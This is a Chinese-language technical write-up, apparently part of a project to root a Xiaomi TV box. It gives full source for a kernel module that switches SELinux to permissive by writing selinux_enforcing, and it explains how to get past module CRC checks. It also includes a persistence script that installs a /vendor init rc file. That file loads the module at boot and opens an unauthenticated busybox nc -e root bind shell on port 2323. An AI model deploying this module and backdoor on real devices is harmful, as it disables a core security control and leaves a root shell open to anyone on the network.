# 05 · 模块 + 持久化：从 Permissive 到「重启不掉的 root shell」

## 5.1 `lcs_perm.ko`：把 `selinux_enforcing` 写成 0

`module/lcs_perm.c`（原文 40 行不到）：

```c
extern void *__symbol_get(const char *symbol);
typedef unsigned long (*kallsyms_lookup_name_t)(const char *);

static int *g_enforcing;

static int __init lcs_perm_init(void) {
    kallsyms_lookup_name_t lookup;
    int *p;

    lookup = (kallsyms_lookup_name_t)__symbol_get("kallsyms_lookup_name");
    if (!lookup) return -ENOENT;

    p = (int *)lookup("selinux_enforcing");
    if (!p) return -ENOENT;

    g_enforcing = p;
    pr_info("LCS-PERM: enforce old=%d\n", *p);
    WRITE_ONCE(*p, 0);
    return 0;
}
static void __exit lcs_perm_exit(void) { if (g_enforcing) WRITE_ONCE(*g_enforcing, 1); }
module_init(lcs_perm_init); module_exit(lcs_perm_exit);
```

要点：

- **`kallsyms_lookup_name` 不在导出符号表** → 直接 `extern` 引用会因 CRC 缺失编不过。
  改用 **`__symbol_get("kallsyms_lookup_name")`**（`__symbol_get` 是导出的，CRC
  `0x868784cb` 已从设备收割）；`__symbol_get` 会到 kallsyms 查名字并且不校验 CRC；
- 拿到 lookup 后查 `"selinux_enforcing"`（`int`，1= enforcing / 0= permissive）→ `WRITE_ONCE(*p, 0)`；
- exit 还原 1（卸载时会回 enforcing；但开机 early-init insmod，一般不会卸）。

没有这一步之前：**SELinux Enforcing** 下即使拿到 uid0（init 域）也处处受限（`/proc/kallsyms`
EACCES 等）。`lcs_perm` 一下去，整个世界就开了（`getenforce` → `Permissive`）。

## 5.2 模块怎么编（`CONFIG_MODVERSIONS=y` 那一关）

设备：`CONFIG_MODVERSIONS=y`，`CONFIG_MODULE_SIG` **未开**，
`/proc/config.gz` 可读（可用做 .config）。

1. 在 PC 上取 **khadas 4.9.113 的 kbuild worktree**（`<你的 kbuild 树>`），
   用设备的 `/proc/config.gz` → `make olddefconfig` → `modules_prepare`；
2. **`Module.symvers` 的设备 CRC**：不是从自己 build 的 vmlinux 来（链接顺序/配置不同，CRC 不对），
   而是**从设备上 30 个 vendor .ko 的 `__versions` 段收割**——803 条 CRC →
   `artifacts/lcs_device_symvers.txt`（`module_layout=0x3e622b5c`、`printk=0x27e1a049`、
   `__aeabi_unwind_cpp_pr1=0x2e5810c6`、`__symbol_get=0x868784cb` 等）；
3. 编译出的 vermagic 必须逐字符相符：

```
vermagic = 4.9.y SMP preempt mod_unload modversions ARMv7
```

4. 产物（当时）：
   - `lcs_test.ko` 65692 B（md5 `c1a664be7cc73487a74a3eba3cc44cd1`）—— 最小加载试验
   - `lcs_res.ko` 66396 B（`8d1d0b9a264ccf154ce368bf041fbe64`）—— 驻留验证（`/proc/modules` 出现）
   - `lcs_perm.ko` 67464 B（`464a7c73c1f0379b58e00d5f62cc0fa2`）—— **最终**

## 5.3 持久化（persist5.sh，最终版）

`lcs_perm.ko` 只是“这一次开机”。要**重启不掉**，把它放 / 进 init 的启动脚本：

```sh
#!/system/bin/sh
exec > /data/diagnosis/persist5.log 2>&1
echo "== persist5 start id=$(id) enforce=$(getenforce) =="
mount -o remount,rw /vendor; echo "A1 remount_vendor_rw=$?"
cat > /vendor/etc/init/lcs_perm.rc <<'RCEOF'
on early-init
    insmod /vendor/lib/modules/lcs_perm.ko

service lcs_root /vendor/xbin/busybox nc -ll -p 2323 -e /system/bin/sh
    class core
    user root
    group root
    seclabel u:r:su:s0

service lcs_adb /vendor/bin/lcs_adb.sh
    class core
    oneshot
    user root
    group root
    seclabel u:r:su:s0
RCEOF
chmod 644 /vendor/etc/init/lcs_perm.rc
chcon u:object_r:vendor_file:s0 /vendor/etc/init/lcs_perm.rc
sync
mount -o remount,ro /vendor
```

`lcs_adb.sh`（开机把被 `com.xiaomi.mitv.settings` 关掉的 adb 抢回来）：

```sh
#!/system/bin/sh
i=0
while [ $i -lt 24 ]; do
    cmd settings put global adb_enabled 1
    sleep 6
    i=$((i+1))
done
```

> 早期 version（persist.sh）还做过：
> - 把 `/vendor/lib/modules/lcs_perm.ko` 也拷过去（**rc 里 `insmod` 需要 ko 在 /vendor**）；
> - 把 `ro.debuggable=0→1`（`/default.prop` 和 `/system/etc/prop.default` 是同一个文件的 symlink；
>   `sed` 同长度替换）；
> - `/system/xbin/lcs_su` setuid 实验（**无效**——见 `docs/01` §5.3）。

## 5.4 三个必须知道的“失传之作”（踩坑）

1. **`seclabel` 是最后一道钥匙。**
   一开始 rc 里没写 `seclabel`：init 直接拒启动该 service，并打印
   `File ... has incorrect label or no domain transition from ... to another SELinux domain defined`
   （从 `/init` 二进制里确认的字符串）。
   把 service 显式标上 `seclabel u:r:su:s0` 后才肯起。
   （`/vendor` 里的可执行文件是 vendor_file，一它没有给 `su`/其他域的过渡，必须显式说清。）
2. **`class core` 才自动起**：vendor rc 里 service 不写 `class core` 不会随 init 自动启动。
   试过 `on property:sys.boot_completed=1` + `start lcs_adb`（**没生效**，原因未深究）→ 最终改
   `class core` 自动起。
3. **`user root` / `group root` 要写全**；`oneshot` 只跑一次（正合适）。

## 5.5 重启后的验收

```
adb connect <box>:5555      → 自动开（不手动开）
nc <box> 2323               → shell: id → uid=0(root) gid=0(root) context=u:r:su:s0
getenforce                  → Permissive
cat /proc/modules           → lcs_perm ... Live
getprop ro.debuggable       → 1
```

`2323` 的 shell 是怎么来的：`/vendor/xbin/busybox nc -ll -p 2323 -e /system/bin/sh`
（**busybox 的 nc 本来就在** `/vendor/xbin/busybox`，-e 参数在这个 busybox 上可用）。
`u:r:su:s0` 来自 rc 的 `seclabel`。

## 5.6 风险与副作用

- 2323 是**无认证** root shell：局域网/尾网内谁连上都能 root（要不要关：删 rc 的 `lcs_root` 段）。
- Permissive：整个 SELinux 不再 enforcing，系统行为会有细微差别（不影响日常）。
- `ro.debuggable=1`（持久）：对系统无害；只是 adb 死态里 `adb root` 也还是不以 root 跑。
- `lcs_adb` 只循环 24×6s=144s（盖住 settings app 的开机写入即可）。
- 改 /vendor：无 dm-verity/OTA 顾虑；升级/刷机可能覆盖 → 重跑 persist 即可。
